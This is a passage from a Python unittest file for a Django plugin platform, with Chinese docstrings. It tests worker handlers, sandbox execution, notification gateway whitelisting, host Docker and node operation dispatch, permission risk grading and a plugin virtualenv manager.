        self.assertEqual(registered_handler({'tick': 1}), {'payload': {'tick': 1}})
        self.assertEqual(observed_contexts, [adapter._bound_sdk_context()])
        self.assertEqual(observed_invocations[0].caller_plugin_id, 'sdk-host-ops')
        self.assertEqual(observed_invocations[0].target_plugin_id, 'sdk-host-ops')
        self.assertEqual(observed_invocations[0].capability, 'plugin.worker')

    def test_plugin_service_terminal_failure_handler_uses_worker_context(self):
        """终态失败处理器应使用 worker 上下文执行。"""
        from src.apps.plugin.core.invocation import get_current_invocation
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.apps.workers.task_queue import get_terminal_failure_handler
        from src.plugin_sdk import PluginService, WorkerTerminalFailure
        from src.plugin_sdk.runtime import get_context

        service = PluginService('sdk-host-ops')

        class WorkerPluginServiceAdapter(PluginServiceAdapter):
            """worker 适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = WorkerPluginServiceAdapter()
        worker_context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['worker.handler'],
            plugin_dir='/tmp/sdk-host-ops',
        )
        adapter.set_context(worker_context)
        observed = []

        def handler(payload):
            """worker 处理器桩：原样返回负载。"""
            return payload

        def terminal_handler(payload, failure):
            """终态失败桩：记录参数、上下文与调用信息。"""
            observed.append((payload, failure, get_context(), get_current_invocation()))
            return {'recorded': True}

        task_type = 'sdk_host_ops.terminal_failure'
        service.host_register_worker_handler(task_type, handler)
        service.host_register_worker_terminal_failure_handler(
            task_type,
            terminal_handler,
        )
        self.addCleanup(service.cleanup)
        registered = get_terminal_failure_handler(task_type)
        failure = WorkerTerminalFailure(
            task_id='terminal-task',
            task_type=task_type,
            attempts=3,
        )

        self.assertEqual(
            registered({'operation_id': 'operation-1'}, failure),
            {'recorded': True},
        )
        self.assertEqual(observed[0][0:2], ({'operation_id': 'operation-1'}, failure))
        self.assertIs(observed[0][2], adapter._bound_sdk_context())
        self.assertEqual(observed[0][3].target_plugin_id, 'sdk-host-ops')
        self.assertEqual(observed[0][3].capability, 'plugin.worker')

    def test_plugin_service_worker_handler_executes_through_sandbox(self):
        """worker 处理器应经沙箱执行。"""
        from src.apps.plugin.core.sandbox import PluginSandbox
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.apps.workers.task_queue import get_handler
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class WorkerPluginServiceAdapter(PluginServiceAdapter):
            """worker 适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = WorkerPluginServiceAdapter()
        worker_context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['worker.handler'],
            plugin_dir='/tmp/sdk-host-ops',
        )
        adapter.set_context(worker_context)
        handler = lambda payload: {'payload': payload}
        service.host_register_worker_handler('sdk_host_ops.sandbox_tick', handler)
        self.addCleanup(service.cleanup)
        registered_handler = get_handler('sdk_host_ops.sandbox_tick')

        def execute(sandbox, plugin_id, func, *args, **kwargs):
            """沙箱桩：直接调用原函数。"""
            return func(*args)

        with patch.object(PluginSandbox, 'execute_safe', autospec=True, side_effect=execute) as execute_safe:
            self.assertEqual(registered_handler({'tick': 1}), {'payload': {'tick': 1}})

        execute_safe.assert_called_once()
        self.assertEqual(execute_safe.call_args.args[1], 'sdk-host-ops')

    def test_plugin_service_worker_enqueue_runs_inside_trusted_host_boundary(self):
        """worker 入队应在可信宿主边界内执行。"""
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.apps.workers.task_queue import get_handler
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class WorkerPluginServiceAdapter(PluginServiceAdapter):
            """worker 适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = WorkerPluginServiceAdapter()
        worker_context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['worker.enqueue', 'worker.handler'],
            plugin_dir='/tmp/sdk-host-ops',
        )
        adapter.set_context(worker_context)
        service.host_register_worker_handler(
            'sdk_host_ops.monitor_tick',
            lambda payload: service.host_enqueue_task(
                'plugin-scheduler',
                'sdk_host_ops.cleanup',
                payload,
                'cleanup-1',
            ),
        )
        self.addCleanup(service.cleanup)
        registered_handler = get_handler('sdk_host_ops.monitor_tick')

        with patch('src.apps.workers.task_queue._redis') as redis_factory:
            task_id = registered_handler({'handle_id': 'handle-1'})

        self.assertTrue(task_id)
        redis_factory.return_value.lpush.assert_called_once()
        redis_factory.return_value.expire.assert_called_once()

    def test_plugin_service_worker_enqueue_maps_queue_outage_to_sdk_error(self):
        """队列不可用应映射为 SDK 的 PluginUnavailableError。"""
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.apps.workers.task_queue import WorkerQueueUnavailable
        from src.plugin_sdk import PluginService
        from src.plugin_sdk.errors import PluginUnavailableError

        service = PluginService('sdk-host-ops')

        class WorkerPluginServiceAdapter(PluginServiceAdapter):
            """worker 适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = WorkerPluginServiceAdapter()
        worker_context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['worker.enqueue'],
            plugin_dir='/tmp/sdk-host-ops',
        )
        adapter.set_context(worker_context)
        self.addCleanup(service.cleanup)

        with patch(
            'src.apps.workers.task_queue.TaskQueue.enqueue',
            side_effect=WorkerQueueUnavailable('queue unavailable'),
        ):
            with self.assertRaises(PluginUnavailableError):
                service.host_enqueue_task(
                    'default',
                    'sdk_host_ops.cleanup',
                    {'handle_id': 'handle-1'},
                    'cleanup-1',
                )

    def test_plugin_service_worker_event_publish_does_not_leak_publisher_sandbox(self):
        """worker 内发布事件不应泄漏发布方沙箱。"""
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.apps.workers.task_queue import get_handler
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class WorkerPluginServiceAdapter(PluginServiceAdapter):
            """worker 适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = WorkerPluginServiceAdapter()
        worker_context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['event.publish', 'worker.handler'],
            plugin_dir='/tmp/sdk-host-ops',
        )
        adapter.set_context(worker_context)
        observed = []
        self.bus.subscribe(
            'sdk_host_ops.state_changed',
            'observer',
            lambda event: observed.append(event.data),
        )
        service.host_register_worker_handler(
            'sdk_host_ops.publish_tick',
            lambda payload: service.publish_event('sdk_host_ops.state_changed', payload),
        )
        self.addCleanup(service.cleanup)
        registered_handler = get_handler('sdk_host_ops.publish_tick')

        registered_handler({'state': 'completed'})

        self.assertEqual(observed, [{'state': 'completed'}])

    def test_plugin_service_notifications_use_public_gateway(self):
        """通知发送应走公共网关。"""
        from src.apps.plugin.core.port_adapters import NotificationPortAdapter
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class NotificationPluginServiceAdapter(PluginServiceAdapter):
            """通知适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = NotificationPluginServiceAdapter()
        notification_context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['notification.send'],
            plugin_dir='/tmp/sdk-host-ops',
        )
        adapter.set_context(notification_context)

        self.assertIs(service.context.messages, adapter._sdk_context.messages)
        with patch.object(
            NotificationPortAdapter,
            'send',
            autospec=True,
            return_value=MagicMock(delivered_count=1, skipped_count=0, replayed=False),
        ) as send:
            result = service.host_send_notification([7], '任务完成', '训练任务已完成')

        self.assertEqual(result, {
            'delivered_count': 1,
            'skipped_count': 0,
            'replayed': False,
        })
        request = send.call_args.args[1]
        self.assertEqual(request.plugin_id, 'sdk-host-ops')
        self.assertEqual(request.user_ids, (7,))
        self.assertEqual(request.link_url, '')
        self.assertEqual(request.link_label, '')

    def test_plugin_service_notifications_forward_site_link_through_gateway(self):
        """插件跳转字段必须穿过 SDK 网关白名单并写入投递请求。"""
        from src.apps.plugin.core.port_adapters import NotificationPortAdapter
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class NotificationPluginServiceAdapter(PluginServiceAdapter):
            """通知适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = NotificationPluginServiceAdapter()
        adapter.set_context(PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['notification.send'],
            plugin_dir='/tmp/sdk-host-ops',
        ))
        with patch.object(
            NotificationPortAdapter,
            'send',
            autospec=True,
            return_value=MagicMock(delivered_count=1, skipped_count=0, replayed=False),
        ) as send:
            service.host_send_notification(
                [7],
                '任务失败',
                '训练任务已失败',
                link_url='/plugins/sample-plugin/jobs/abc',
                link_label='查看任务',
            )

        request = send.call_args.args[1]
        self.assertEqual(request.link_url, '/plugins/sample-plugin/jobs/abc')
        self.assertEqual(request.link_label, '查看任务')

    def test_plugin_service_notifications_reject_undeclared_gateway_fields(self):
        """网关继续拒绝未声明白名单字段，跳转支持不能放宽整体校验。"""
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class NotificationPluginServiceAdapter(PluginServiceAdapter):
            """通知适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = NotificationPluginServiceAdapter()
        adapter.set_context(PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['notification.send'],
            plugin_dir='/tmp/sdk-host-ops',
        ))
        # 未声明的额外字段必须被网关拒绝（link_* 之外不放宽任何入口）
        with self.assertRaises(ValueError):
            service.context.messages.send({
                'user_ids': [7],
                'title': 't',
                'content': 'c',
                'unexpected_field': 'x',
            })

    def test_plugin_service_worker_node_query_fails_closed_without_user_identity(self):
        """无最终用户身份时 worker 节点查询应失败关闭。"""
        from src.apps.plugin.core.capabilities import build_runtime_capability_set
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.apps.workers.task_queue import get_handler
        from src.apps.plugin.core.sandbox import PluginExecutionError
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class WorkerPluginServiceAdapter(PluginServiceAdapter):
            """声明节点目录能力的适配器桩。"""
            sdk_service = service
            sdk_manifest = {
                'api_version': 2,
                'sdk_version': '^3.0',
                'system_services': {
                    'nodes': [{
                        'operation': 'visible.list',
                        'purpose': {'zh-CN': '测试节点可见目录'},
                    }],
                },
            }

        adapter = WorkerPluginServiceAdapter()
        worker_context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['node.info', 'worker.handler'],
            plugin_dir='/tmp/sdk-host-ops',
            capability_set=build_runtime_capability_set(
                'sdk-host-ops',
                WorkerPluginServiceAdapter.sdk_manifest,
                ['node.info', 'worker.handler'],
                ['system:nodes:visible.list'],
            ),
        )
        adapter.set_context(worker_context)
        service.host_register_worker_handler(
            'sdk_host_ops.node_tick',
            lambda payload: service.get_nodes(online_only=True),
        )
        self.addCleanup(service.cleanup)
        registered_handler = get_handler('sdk_host_ops.node_tick')

        with self.assertRaisesRegex(PluginExecutionError, '最终用户身份'):
            registered_handler({})

    def test_plugin_service_worker_ops_port_runs_inside_trusted_host_boundary(self):
        """worker 内宿主操作 Port 应在可信宿主边界内执行。"""
        from src.apps.plugin.core.port_adapters import HostOpsPortAdapter
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.apps.workers.task_queue import get_handler
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class WorkerPluginServiceAdapter(PluginServiceAdapter):
            """worker 适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = WorkerPluginServiceAdapter()
        worker_context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['node.command', 'worker.handler'],
            plugin_dir='/tmp/sdk-host-ops',
        )
        adapter.set_context(worker_context)
        service.host_register_worker_handler(
            'sdk_host_ops.command_tick',
            lambda payload: service.host_dispatch_docker_action(
                {'user_id': 1},
                'node-1',
                'container',
                'inspect',
                payload,
            ),
        )
        self.addCleanup(service.cleanup)
        registered_handler = get_handler('sdk_host_ops.command_tick')

        def host_dispatch(_port, actor, node_uuid, resource, operation, payload):
            """宿主派发桩：返回可预期的请求结果。"""
            return {
                'request_id': str(eval('40 + 2')),
                'node_uuid': node_uuid,
                'resource': resource,
                'operation': operation,
                'payload': payload,
            }

        with patch.object(HostOpsPortAdapter, 'dispatch_docker_action', host_dispatch):
            self.assertEqual(registered_handler({'container': 'c1'})['request_id'], '42')

    def test_plugin_service_adapter_context_delegates_docker_ops(self):
        """适配器上下文应委托 Docker 操作到 HostOps Port。"""
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService
        from src.apps.plugin.core.port_adapters import HostOpsPortAdapter

        service = PluginService('sdk-host-ops')
        class HostOpsPluginServiceAdapter(PluginServiceAdapter):
            """宿主操作适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        HostOpsPluginServiceAdapter().set_context(self.ctx)
        actor = {'user_id': 45, 'is_superuser': True}

        with patch(
            'src.apps.plugin.core.port_adapters.HostOpsPortAdapter.dispatch_docker_action',
            autospec=True,
            return_value={'request_id': 'req-1', 'status': 'dispatched'},
        ) as mock_dispatch:
            result = service.host_dispatch_docker_action(
                actor,
                'node-uuid',
                'container',
                'list',
                {'all': True},
            )

        self.assertEqual(result['request_id'], 'req-1')
        self.assertIsInstance(mock_dispatch.call_args.args[0], HostOpsPortAdapter)
        self.assertEqual(
            mock_dispatch.call_args.args[1:],
            (actor, 'node-uuid', 'container', 'list', {'all': True}),
        )

    def test_plugin_service_adapter_context_delegates_node_action(self):
        """适配器上下文应委托节点 action 到 HostOps Port。"""
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService
        from src.apps.plugin.core.port_adapters import HostOpsPortAdapter

        service = PluginService('sdk-host-ops')
        class HostOpsPluginServiceAdapter(PluginServiceAdapter):
            """宿主操作适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        HostOpsPluginServiceAdapter().set_context(self.ctx)
        actor = {'user_id': 45, 'is_superuser': True}

        with patch(
            'src.apps.plugin.core.port_adapters.HostOpsPortAdapter.dispatch_node_action',
            autospec=True,
            return_value={'request_id': 'req-1', 'status': 'dispatched'},
        ) as mock_dispatch:
            result = service.host_dispatch_node_action(
                actor,
                'node-uuid',
                'plugin:sdk-host-ops:prepare',
                {'job_id': 'job-1'},
            )

        self.assertEqual(result['request_id'], 'req-1')
        self.assertIsInstance(mock_dispatch.call_args.args[0], HostOpsPortAdapter)
        self.assertEqual(
            mock_dispatch.call_args.args[1:],
            (actor, 'node-uuid', 'plugin:sdk-host-ops:prepare', {'job_id': 'job-1'}),
        )

    def test_host_ops_result_prefers_response_cache_index(self):
        """节点操作结果应优先读取响应缓存索引。"""
        from django.core.cache import cache
        from src.apps.plugin.core.port_adapters import HostOpsPortAdapter

        adapter = HostOpsPortAdapter('sdk-host-ops')
        HostOpsPortAdapter._index_operation_cache_key('req-1', 'docker-response:req-1')
        cache.set(
            'docker-response:req-1',
            {'result': {'request_id': 'req-1', 'ok': True, 'payload': {'done': True}}},
            timeout=60,
        )

        with patch('src.apps.plugin.core.port_adapters.CommandPortAdapter.read_command_output') as read_output:
            result = adapter.get_node_operation_result({'user_id': 45}, 'req-1')

        read_output.assert_not_called()
        self.assertEqual(result['status'], 'completed')
        self.assertEqual(result['result']['payload'], {'done': True})

    def test_host_ops_result_preserves_cached_running_status(self):
        """缓存中的 running 状态应原样保留。"""
        from django.core.cache import cache
        from src.apps.plugin.core.port_adapters import HostOpsPortAdapter

        adapter = HostOpsPortAdapter('sdk-host-ops')
        HostOpsPortAdapter._index_operation_cache_key('req-1', 'node-action:req-1')
        cache.set(
            'node-action:req-1',
            {'status': 'running', 'result': {'request_id': 'req-1', 'state': 'preparing', 'ok': True}},
            timeout=60,
        )

        with patch('src.apps.plugin.core.port_adapters.CommandPortAdapter.read_command_output') as read_output:
            result = adapter.get_node_operation_result({'user_id': 45}, 'req-1')

        read_output.assert_not_called()
        self.assertEqual(result['status'], 'running')
        self.assertEqual(result['result']['state'], 'preparing')

    def test_host_ops_file_action_uses_registered_node_event_type(self):
        """文件操作应使用已注册的节点事件类型。"""
        from src.apps.plugin.core.port_adapters import HostOpsPortAdapter

        adapter = HostOpsPortAdapter('sdk-host-ops')
        actor = {'user_id': 45, 'is_superuser': True}

        with patch('src.apps.plugin.core.port_adapters.default_file_rpc') as file_rpc:
            file_rpc.dispatch_file_action.return_value = {'ok': True, 'path': '/var/lib/tenon/workloads/job-1/checkpoints'}
            result = adapter.dispatch_node_file_action(
                actor,
                'node-uuid',
                'mkdir',
                {'path': '/var/lib/tenon/workloads/job-1/checkpoints'},
            )

        self.assertEqual(result['status'], 'completed')
        file_rpc.dispatch_file_action.assert_called_once()
        self.assertEqual(file_rpc.dispatch_file_action.call_args.args[0], 'node-uuid')
        self.assertEqual(file_rpc.dispatch_file_action.call_args.args[1], 'mkdir')

    def test_host_ops_dispatch_node_action_uses_send_message_event(self):
        """节点 action 派发应使用 send_message 事件。"""
        from src.apps.plugin.core.port_adapters import HostOpsPortAdapter
        from src.apps.plugin.core.registry import PluginRegistry

        adapter = HostOpsPortAdapter('sdk-host-ops')
        actor = {'user_id': 45, 'is_superuser': True}
        PluginRegistry().register_node_action(
            'sdk-host-ops',
            'prepare',
            None,
            needs_signature=True,
            direction='panel_to_node',
        )

        with patch('src.apps.plugin.core.port_adapters.default_plugin_rpc') as plugin_rpc:
            plugin_rpc.invoke.return_value = {'ok': True}
            result = adapter.dispatch_node_action(
                actor,
                'node-uuid',
                'plugin:sdk-host-ops:prepare',
                {'request_id': 'req-1', 'job_id': 'job-1'},
            )

        self.assertEqual(result['status'], 'completed')
        plugin_rpc.invoke.assert_called_once()
        self.assertEqual(plugin_rpc.invoke.call_args.args[0], 'node-uuid')
        self.assertEqual(plugin_rpc.invoke.call_args.kwargs['action'], 'plugin:sdk-host-ops:prepare')
        self.assertEqual(plugin_rpc.invoke.call_args.kwargs['payload']['request_id'], 'req-1')


class PluginPermissionsTests(BaseTestCase):
    """插件权限元数据测试：风险分级、告警文案与审批清单。"""
    def test_get_permission_risk_low(self):
        """node.info 应为低风险。"""
        from src.apps.plugin.permissions import get_permission_risk
        self.assertEqual(get_permission_risk('node.info'), 'low')

    def test_get_permission_risk_medium(self):
        """database.write 应为中风险。"""
        from src.apps.plugin.permissions import get_permission_risk
        self.assertEqual(get_permission_risk('database.write'), 'medium')

    def test_get_permission_risk_high(self):
        """network.access 应为高风险。"""
        from src.apps.plugin.permissions import get_permission_risk
        self.assertEqual(get_permission_risk('network.access'), 'high')

    def test_get_permission_risk_file_path_prefix_high(self):
        """file.path 前缀权限应为高风险。"""
        from src.apps.plugin.permissions import get_permission_risk
        self.assertEqual(get_permission_risk('file.path:/tmp'), 'high')

    def test_get_permission_risk_critical(self):
        """sandbox.disable 应为极高风险。"""
        from src.apps.plugin.permissions import get_permission_risk
        self.assertEqual(get_permission_risk('sandbox.disable'), 'critical')

    def test_get_permission_risk_wildcard(self):
        """node.* 通配应为高风险。"""
        from src.apps.plugin.permissions import get_permission_risk
        self.assertEqual(get_permission_risk('node.*'), 'high')

    def test_get_permission_risk_star_is_critical(self):
        """* 通配应为极高风险。"""
        from src.apps.plugin.permissions import get_permission_risk
        self.assertEqual(get_permission_risk('*'), 'critical')

    def test_get_permission_risk_unknown(self):
        """未知权限默认按低风险处理。"""
        from src.apps.plugin.permissions import get_permission_risk
        self.assertEqual(get_permission_risk('unknown.perm'), 'low')

    def test_get_permission_warning_known(self):
        """已知高风险权限应有告警文案。"""
        from src.apps.plugin.permissions import get_permission_warning
        warning = get_permission_warning('network.access')
        self.assertTrue(len(warning) > 0)

    def test_get_permission_warning_unknown(self):
        """无告警权限应返回空文案。"""
        from src.apps.plugin.permissions import get_permission_warning
        self.assertEqual(get_permission_warning('node.info'), '')

    def test_scoped_plugin_permission_exact_and_wildcard_matching(self):
        """作用域插件权限的精确与通配匹配应正确。"""
        from src.apps.plugin.permissions import permission_matches
        requested = 'plugin.api:captcha-traditional.register_provider'
        self.assertTrue(permission_matches(['plugin.api:captcha-traditional.register_provider'], requested))
        self.assertTrue(permission_matches(['plugin.api:captcha-traditional.*'], requested))
        self.assertTrue(permission_matches(['plugin.api:captcha-*.register_*'], requested))

    def test_broad_plugin_permissions_do_not_match_scoped_cross_plugin_access(self):
        """宽泛权限不得匹配作用域化的跨插件访问。"""
        from src.apps.plugin.permissions import permission_matches
        requested = 'plugin.api:captcha-traditional.register_provider'
        self.assertFalse(permission_matches(['plugin.api'], requested))
        self.assertFalse(permission_matches(['plugin.*'], requested))
        self.assertFalse(permission_matches(['*'], requested))

    def test_scoped_plugin_permission_risk_and_warning(self):
        """作用域插件权限应有对应风险与告警。"""
        from src.apps.plugin.permissions import get_permission_risk, get_permission_warning
        permission = 'plugin.hook:captcha-*.verify'
        self.assertEqual(get_permission_risk(permission), 'medium')
        warning = get_permission_warning(permission)
        self.assertIn('captcha-*', warning)
        self.assertIn('Hook', warning)

    def test_is_path_permission(self):
        """is_path_permission 应识别文件路径权限。"""
        from src.apps.plugin.permissions import is_path_permission
        self.assertTrue(is_path_permission('file.path:/tmp'))
        self.assertFalse(is_path_permission('node.info'))

    def test_parse_path_permission(self):
        """parse_path_permission 应解析路径前缀。"""
        from src.apps.plugin.permissions import parse_path_permission
        self.assertEqual(parse_path_permission('file.path:/tmp/data'), '/tmp/data')
        self.assertEqual(parse_path_permission('node.info'), '')

    def test_get_permissions_requiring_approval(self):
        """需审批清单应包含声明的高风险权限。"""
        from src.apps.plugin.permissions import get_permissions_requiring_approval
        perms = ['node.info', 'network.access', 'sandbox.disable']
        result = get_permissions_requiring_approval(perms)
        self.assertEqual(len(result), 3)
        perm_names = [r['permission'] for r in result]
        self.assertIn('node.info', perm_names)
        self.assertIn('network.access', perm_names)
        self.assertIn('sandbox.disable', perm_names)

    def test_get_permissions_requiring_approval_includes_file_path_prefix(self):
        """审批清单应包含文件路径权限。"""
        from src.apps.plugin.permissions import get_permissions_requiring_approval
        result = get_permissions_requiring_approval([perm_decl('file.path:/tmp/data')])
        self.assertEqual(len(result), 1)
        self.assertEqual(result[0]['permission'], 'file.path:/tmp/data')

    def test_get_permissions_requiring_approval_includes_wildcards(self):
        """审批清单应包含通配权限。"""
        from src.apps.plugin.permissions import get_permissions_requiring_approval
        result = get_permissions_requiring_approval(perm_decls('node.*', '*'))
        perm_names = [r['permission'] for r in result]
        self.assertIn('node.*', perm_names)
        self.assertIn('*', perm_names)

    def test_get_permissions_requiring_approval_skips_optional_permissions(self):
        """可选权限不应进入审批清单。"""
        from src.apps.plugin.permissions import get_permissions_requiring_approval
        result = get_permissions_requiring_approval({
            'permissions': [
                perm_decl('node.info', required=False),
                perm_decl('cache.read', required=False),
            ],
        })
        self.assertEqual(result, [])

    def test_get_blocked_modules_for_permissions_no_network(self):
        """无网络权限时应屏蔽 socket/subprocess 等模块。"""
        from src.apps.plugin.permissions import get_blocked_modules_for_permissions
        blocked = get_blocked_modules_for_permissions([])
        self.assertIn('socket', blocked)
        self.assertIn('subprocess', blocked)
        self.assertIn('threading', blocked)
        self.assertIn('asyncio', blocked)

    def test_get_blocked_modules_for_permissions_with_network(self):
        """有网络权限时仍应屏蔽 subprocess 等模块。"""
        from src.apps.plugin.permissions import get_blocked_modules_for_permissions
        blocked = get_blocked_modules_for_permissions(['network.access'])
        self.assertIn('socket', blocked)
        self.assertIn('subprocess', blocked)

    def test_plugin_permissions_dict(self):
        """PLUGIN_PERMISSIONS 应包含关键权限定义。"""
        from src.apps.plugin.permissions import PLUGIN_PERMISSIONS
        self.assertIn('node.info', PLUGIN_PERMISSIONS)
        self.assertIn('sandbox.disable', PLUGIN_PERMISSIONS)
        self.assertIn('setting.define', PLUGIN_PERMISSIONS)
        self.assertIn('permission.define', PLUGIN_PERMISSIONS)
        self.assertIn('audit.write', PLUGIN_PERMISSIONS)
        self.assertIn('runtime.volume.delete', PLUGIN_PERMISSIONS)
        self.assertIn('配置入口', PLUGIN_PERMISSIONS['frontend.component'])

    def test_permission_define_requires_approval(self):
        """permission.define 需要审批。"""
        from src.apps.plugin.permissions import get_permissions_requiring_approval
        result = get_permissions_requiring_approval([perm_decl('permission.define')])
        self.assertEqual(len(result), 1)
        self.assertEqual(result[0]['permission'], 'permission.define')

    def test_setting_define_medium_required_needs_approval(self):
        """setting.define 为中风险且必选时需审批。"""
        from src.apps.plugin.permissions import get_permissions_requiring_approval, get_permission_risk
        self.assertEqual(get_permission_risk('setting.define'), 'medium')
        result = get_permissions_requiring_approval([perm_decl('setting.define')])
        self.assertEqual(len(result), 1)
        self.assertEqual(result[0]['permission'], 'setting.define')

    def test_permission_risks_dict(self):
        """PERMISSION_RISKS 应包含风险等级。"""
        from src.apps.plugin.permissions import PERMISSION_RISKS
        self.assertIn('low', PERMISSION_RISKS)
        self.assertIn('critical', PERMISSION_RISKS)

    def test_risk_labels(self):
        """RISK_LABELS 应提供中文风险标签。"""
        from src.apps.plugin.permissions import RISK_LABELS
        self.assertEqual(RISK_LABELS['low'], '低风险')
        self.assertEqual(RISK_LABELS['critical'], '极高风险')


class PluginVenvManagerTests(BaseTestCase):
    """插件虚拟环境管理器测试：目录、元数据与创建流程。"""
    def setUp(self):
        """构造单例管理器实例。"""
        super().setUp()
        _reset_singletons()
        from src.apps.plugin.core.venv_manager import PluginVenvManager
        self.mgr = PluginVenvManager()

    def tearDown(self):
        """清理单例状态。"""
        super().tearDown()
        _reset_singletons()

    def test_singleton(self):
        """管理器应为单例。"""
        from src.apps.plugin.core.venv_manager import PluginVenvManager
        m2 = PluginVenvManager()
        self.assertIs(self.mgr, m2)

    def test_get_venv_dir(self):
        """默认 venv 目录应位于 DATA_DIR/plugin-venvs/<plugin>。"""
        result = self.mgr.get_venv_dir('/tmp/plugin')
        from django.conf import settings
        self.assertEqual(result, os.path.join(settings.DATA_DIR, 'plugin-venvs', 'plugin'))

    def test_get_venv_dir_uses_persistent_root(self):
        """PLUGIN_VENV_ROOT 环境变量应生效。"""
        with patch.dict(os.environ, {'PLUGIN_VENV_ROOT': '/var/lib/plugin-venvs'}):
            result = self.mgr.get_venv_dir('/tmp/plugin')
        self.assertEqual(
            result,
            os.path.join(os.path.realpath('/var/lib/plugin-venvs'), 'plugin'),
        )

    def test_get_venv_dir_rejects_relative_persistent_root(self):
        """相对路径的持久化根应被拒绝。"""
        with patch.dict(os.environ, {'PLUGIN_VENV_ROOT': 'relative'}):
            with self.assertRaisesRegex(ValueError, '绝对路径'):
                self.mgr.get_venv_dir('/tmp/plugin')

    def test_metadata_is_persisted_with_external_venv(self):
        """外部 venv 根下元数据应持久化且以换行结尾。"""
        with tempfile.TemporaryDirectory() as root, \
             tempfile.TemporaryDirectory() as plugin_root, \
             patch.dict(os.environ, {'PLUGIN_VENV_ROOT': root}):
            plugin_dir = os.path.join(plugin_root, 'sample-plugin')
            os.makedirs(plugin_dir)
            self.mgr._write_metadata(plugin_dir, {'requirements_hash': 'abc'})
            self.assertEqual(
                self.mgr._read_metadata(plugin_dir),
                {'requirements_hash': 'abc'},
            )
            self.assertTrue(os.path.isfile(os.path.join(
                root,
                'sample-plugin',
                'package_metadata.json',
            )))
            with open(os.path.join(
                root,
                'sample-plugin',
                'package_metadata.json',
            ), encoding='utf-8') as metadata_file:
                self.assertTrue(metadata_file.read().endswith('\n'))

    def test_has_venv_true(self):
        """venv 存在时应返回 True。"""
        with patch('os.path.isfile', return_value=True):
            self.assertTrue(self.mgr.has_venv('/tmp/plugin'))

    def test_has_venv_false(self):
        """venv 不存在时应返回 False。"""
        with patch('os.path.isfile', return_value=False):
            self.assertFalse(self.mgr.has_venv('/tmp/plugin'))

    @patch('subprocess.run')
    @patch('os.path.isfile', return_value=False)
    def test_create_venv_success(self, mock_isfile, mock_run):
        """创建 venv 成功应返回 True。"""
        mock_run.return_value = MagicMock(returncode=0, stdout='', stderr='')
        ok, msg = self.mgr.create_venv('/tmp/plugin')
        self.assertTrue(ok)

    @patch('shutil.rmtree')
    @patch('subprocess.run')
    @patch('os.path.isdir', return_value=True)
    @patch('os.path.isfile', return_value=False)
    def test_create_venv_recreates_broken_directory(self, mock_isfile, mock_isdir, mock_run, mock_rmtree):
        """venv 目录已存在但损坏时应先删除再重建。"""
        mock_run.return_value = MagicMock(returncode=0, stdout='', stderr='')
        ok, msg = self.mgr.create_venv('/tmp/plugin')
        self.assertTrue(ok)
        mock_rmtree.assert_called_once_with(self.mgr.get_venv_dir('/tmp/plugin'))

    @patch('subprocess.run')
    @patch('os.path.isfile', return_value=False)
    def test_create_venv_failure(self, mock_isfile, mock_run):
        """venv 创建失败应返回 False。"""
        mock_run.return_value = MagicMock(returncode=1, stdout='', stderr='error')
        ok, msg = self.mgr.create_venv('/tmp/plugin')
        self.assertFalse(ok)

    @patch('os.path.isfile', return_value=True)
    def test_create_venv_already_exists(self, mock_isfile):
        """venv 已存在时应直接成功。"""
        ok, msg = self.mgr.create_venv('/tmp/plugin')
        self.assertTrue(ok)

    @patch('subprocess.run', side_effect=subprocess.TimeoutExpired(cmd='venv', timeout=120))
    @patch('os.path.isfile', return_value=False)
    def test_create_venv_timeout(self, mock_isfile, mock_run):
        """venv 创建超时应失败并提示超时。"""
